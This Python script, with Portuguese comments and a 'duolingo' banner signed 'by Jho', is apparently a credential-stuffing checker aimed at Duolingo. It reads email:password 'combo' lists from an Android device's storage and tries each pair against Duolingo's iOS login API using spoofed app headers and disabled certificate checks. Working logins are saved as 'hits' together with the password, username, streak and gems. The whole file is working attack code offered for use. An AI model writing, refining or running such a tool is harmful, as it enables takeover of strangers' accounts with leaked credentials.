import requests
import json
import os
import time
import shutil
from colorama import Fore, Back, Style, init
import logging
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# Configuração para evitar warnings de SSL
requests.packages.urllib3.util.ssl_.DEFAULT_CIPHERS = (
    "TLS_AES_128_GCM_SHA256:TLS_CHACHA20-POLY1305_SHA256:TLS_AES_256_GCM_SHA384:"
    "TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256:TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256:"
    "TLS_ECDHE_ECDSA_WITH_CHACHA20-POLY1305_SHA256:TLS_ECDHE_RSA_WITH_CHACHA20-POLY1305_SHA256:"
    "TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384:TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384:"
    "TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA:TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA:"
    "TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA:TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA:"
    "TLS_RSA_WITH_AES_128_GCM_SHA256:TLS_RSA_WITH_AES_256_GCM_SHA384:"
    "TLS_RSA_WITH_AES_128_CBC_SHA:TLS_RSA_WITH_AES_256_CBC_SHA:TLS_RSA_WITH_3DES_EDE_CBC_SHA:"
    "TLS13-CHACHA20-POLY1305_SHA256:TLS13-AES-128-GCM_SHA256:TLS13-AES-256-GCM_SHA384:"
    "ECDHE:!COMP:TLS13-AES-256-GCM_SHA384:TLS13-CHACHA20-POLY1305_SHA256:TLS13-AES-128-GCM_SHA256"
)
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
logging.captureWarnings(True)

# Inicializa para o uso de cores no terminal
init(autoreset=True)

def get_terminal_size():
    return shutil.get_terminal_size((80, 20))

def print_centered(text, color=Fore.WHITE):
    terminal_width = get_terminal_size().columns
    print(color + text.center(terminal_width))

# Exibir imagem inicial em ASCII art
ascii_art = """
     _             _ _                   
  __| |_   _  ___ | (_)_ __   __ _  ___  
 / _` | | | |/ _ \| | | '_ \ / _` |/ _ \ 
| (_| | |_| | (_) | | | | | | (_| | (_) |
 \__,_|\__,_|\___/|_|_|_| |_|\__, |\___/ 
                             |___/       

"""
for line in ascii_art.splitlines():
    print_centered(line, Fore.LIGHTGREEN_EX)

print_centered("by Jho", Back.CYAN + Fore.BLACK)
print_centered("grupo do Kakashi", Back.CYAN + Fore.BLACK)
print("\n")

def login(email, password):
    url = "https://ios-api-2.duolingo.com/2023-05-23/login"
    headers = {
        "Host": "ios-api-2.duolingo.com",
        "Accept": "*/*",
        "Content-Type": "application/json",
        "X-Amzn-Trace-Id": "User=0",
        "Accept-Encoding": "gzip, deflate, br",
        "User-Agent": "DuolingoMobile/7.41.0 (iPhone; iOS 18.0; Scale/2.00)",
        "Content-Length": "10479",
        "Accept-Language": "en-IQ;q=1.0,ar-IQ;q=0.9,ckb-IQ;q=0.8"
    }
    data = {
        "password": password,
        "distinctId": "unique_id",  # você precisa gerar um GUID único aqui
        "identifier": email,
        "fields": "email,streak,gems,username"
    }
    
    response = requests.post(url, headers=headers, json=data, verify=False)
    
    print()  # Apenas uma linha em branco como separador
    
    if response.status_code == 200:
        print(Fore.GREEN + "Login bem-sucedido!")
        result = response.json()
        print(Fore.GREEN + "DUOLINGO")
        print(Fore.GREEN + f"EMAIL: {email}")
        print(Fore.GREEN + f"SENHA: {password}")
        print(Fore.GREEN + f"USERNAME: {result.get('username')}")
        print(Fore.GREEN + f"STREAK: {result.get('streak')}")
        print(Fore.GREEN + f"GEMS: {result.get('gems')}")
        
        # Salva os dados válidos no arquivo com o formato específico
        hits_path = "/sdcard/Hits/Hits-Duolingo.txt"
        with open(hits_path, 'a') as f:
            f.write("Duolingo\n")
            f.write(f"Email: {email}\n")
            f.write(f"Senha: {password}\n")
            f.write(f"Username: {result.get('username')}\n")
            f.write(f"Streak: {result.get('streak')}\n")
            f.write(f"Gems: {result.get('gems')}\n\n")
    else:
        print(Fore.RED + "Login falhou!")
        print(Fore.RED + "DUOLINGO")
        print(Fore.RED + f"EMAIL: {email}")
        print(Fore.RED + f"SENHA: {password}")

    print()  # Apenas uma linha em branco como separador

def from_combo_file():
    path = "/sdcard/Combo"
    files = [f for f in os.listdir(path) if f.endswith('.txt')]
    
    if not files:
        print(Back.RED + "Nenhum arquivo de combinação encontrado.")
        return
    
    print(Back.BLUE + Fore.WHITE + "Selecione um arquivo para usar:")
    for i, file in enumerate(files):
        print(Fore.CYAN + f"{i + 1}: {file}")
    
    choice = int(input(Fore.CYAN + "Digite o número do arquivo: ")) - 1
    
    if 0 <= choice < len(files):
        with open(os.path.join(path, files[choice]), 'r') as f:
            for line in f:
                email, password = line.strip().split(':')
                login(email, password)
                time.sleep(5)
    else:
        print(Back.RED + "Escolha inválida.")

def main():
    from_combo_file()

if __name__ == "__main__":
    main()